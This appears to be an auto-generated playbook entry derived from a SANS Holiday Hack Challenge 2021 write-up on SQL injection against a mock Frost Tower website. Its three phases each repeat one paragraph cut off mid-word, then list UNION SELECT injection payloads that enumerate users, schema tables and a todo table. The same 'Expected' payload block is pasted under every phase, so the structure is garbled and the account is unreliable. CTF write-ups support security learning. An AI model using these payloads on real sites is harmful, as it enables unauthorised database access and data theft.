# OBJECTIVE 12 - Frost Tower Website Checkup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-824730FE84F97A64`
> Repository: beta-j/SANS-Holiday-Hack-Challenge-2021
> Original path: OBJECTIVE 12 - Frost Tower Website Checkup.md
> Source: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2021/blob/c4aa4494b21d750b8922b0385edba9eb388ec02b/OBJECTIVE%2012%20-%20Frost%20Tower%20Website%20Checkup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** SANS Holiday Hack Challenge 2021
**Difficulty:** 

## Description

Investigate Frost Tower's website for security issues. This source code will be useful in your analysis. In Jack Frost's TODO list, what job position does Jack plan to offer Santa? Ribb Bonbowford, in Santa's dining room, may have some pointers for you.

## Concept

Investigate Frost Tower's website for security issues. This source code will be useful in your analysis. In Jack Frost's TODO list, what job position does Jack plan to offer Santa? Ribb Bonbowford, in Santa's dining room, may have some pointers for you.

## Objective

Reproduce the documented solution for OBJECTIVE 12 - Frost Tower Website Checkup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 3. SQL Injection
- 3. SQL Injection (command 2)
- 3. SQL Injection (command 3)

## Phases

### exploitation: 3. SQL Injection

Now that I had access to the Dashboard, I was able to view details and edit some fields for the users that registered on the *‘Contact Us’* pages. I decided to start looking for a possible SQLi entry point. I did this by searching the code for every instance where there is a SELECT * FROM statement in the code as this could be a potential SQLi entry point. All the website parts I have access to appear to pass on sanitised user input to the SELCT * FROM operation by using the escape()[^1] functio

Documented artifact:
.../detail/1,2 OR 1=1

**Expected:** .../detail/1,2 UNION SELECT * FROM (SELECT 11)A JOIN (SELECT 22)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G;--
...
.../detail/1,2 UNION SELECT * FROM ((SELECT 11)A JOIN (SELECT name FROM users)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G);--
...
.../detail/1,2 UNION SELECT * FROM ((SELECT 11)A JOIN (SELECT table_name FROM information_schema.tables)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G);--
...
.../detail/1,2 UNION SELECT * FROM ((SELECT 11)A JOIN (SELECT note FROM todo)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G);--

### exploitation: 3. SQL Injection (command 2)

Now that I had access to the Dashboard, I was able to view details and edit some fields for the users that registered on the *‘Contact Us’* pages. I decided to start looking for a possible SQLi entry point. I did this by searching the code for every instance where there is a SELECT * FROM statement in the code as this could be a potential SQLi entry point. All the website parts I have access to appear to pass on sanitised user input to the SELCT * FROM operation by using the escape()[^1] functio

Documented artifact:
…/detail/1,2 OR 1=1 ORDER by email

**Expected:** .../detail/1,2 UNION SELECT * FROM (SELECT 11)A JOIN (SELECT 22)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G;--
...
.../detail/1,2 UNION SELECT * FROM ((SELECT 11)A JOIN (SELECT name FROM users)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G);--
...
.../detail/1,2 UNION SELECT * FROM ((SELECT 11)A JOIN (SELECT table_name FROM information_schema.tables)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G);--
...
.../detail/1,2 UNION SELECT * FROM ((SELECT 11)A JOIN (SELECT note FROM todo)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G);--

### exploitation: 3. SQL Injection (command 3)

Now that I had access to the Dashboard, I was able to view details and edit some fields for the users that registered on the *‘Contact Us’* pages. I decided to start looking for a possible SQLi entry point. I did this by searching the code for every instance where there is a SELECT * FROM statement in the code as this could be a potential SQLi entry point. All the website parts I have access to appear to pass on sanitised user input to the SELCT * FROM operation by using the escape()[^1] functio

Documented artifact:
.../detail/1,2 UNION SELECT * FROM users WHERE user_status=1 OR user_status=2

**Expected:** .../detail/1,2 UNION SELECT * FROM (SELECT 11)A JOIN (SELECT 22)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G;--
...
.../detail/1,2 UNION SELECT * FROM ((SELECT 11)A JOIN (SELECT name FROM users)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G);--
...
.../detail/1,2 UNION SELECT * FROM ((SELECT 11)A JOIN (SELECT table_name FROM information_schema.tables)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G);--
...
.../detail/1,2 UNION SELECT * FROM ((SELECT 11)A JOIN (SELECT note FROM todo)B JOIN (SELECT 33)C JOIN (SELECT 44)D JOIN (SELECT 55)E JOIN (SELECT 66)F JOIN (SELECT 77)G);--

## Source

- Repository: `beta-j/SANS-Holiday-Hack-Challenge-2021`
- Path: `OBJECTIVE 12 - Frost Tower Website Checkup.md`
- Commit: `c4aa4494b21d750b8922b0385edba9eb388ec02b`
- URL: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2021/blob/c4aa4494b21d750b8922b0385edba9eb388ec02b/OBJECTIVE%2012%20-%20Frost%20Tower%20Website%20Checkup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
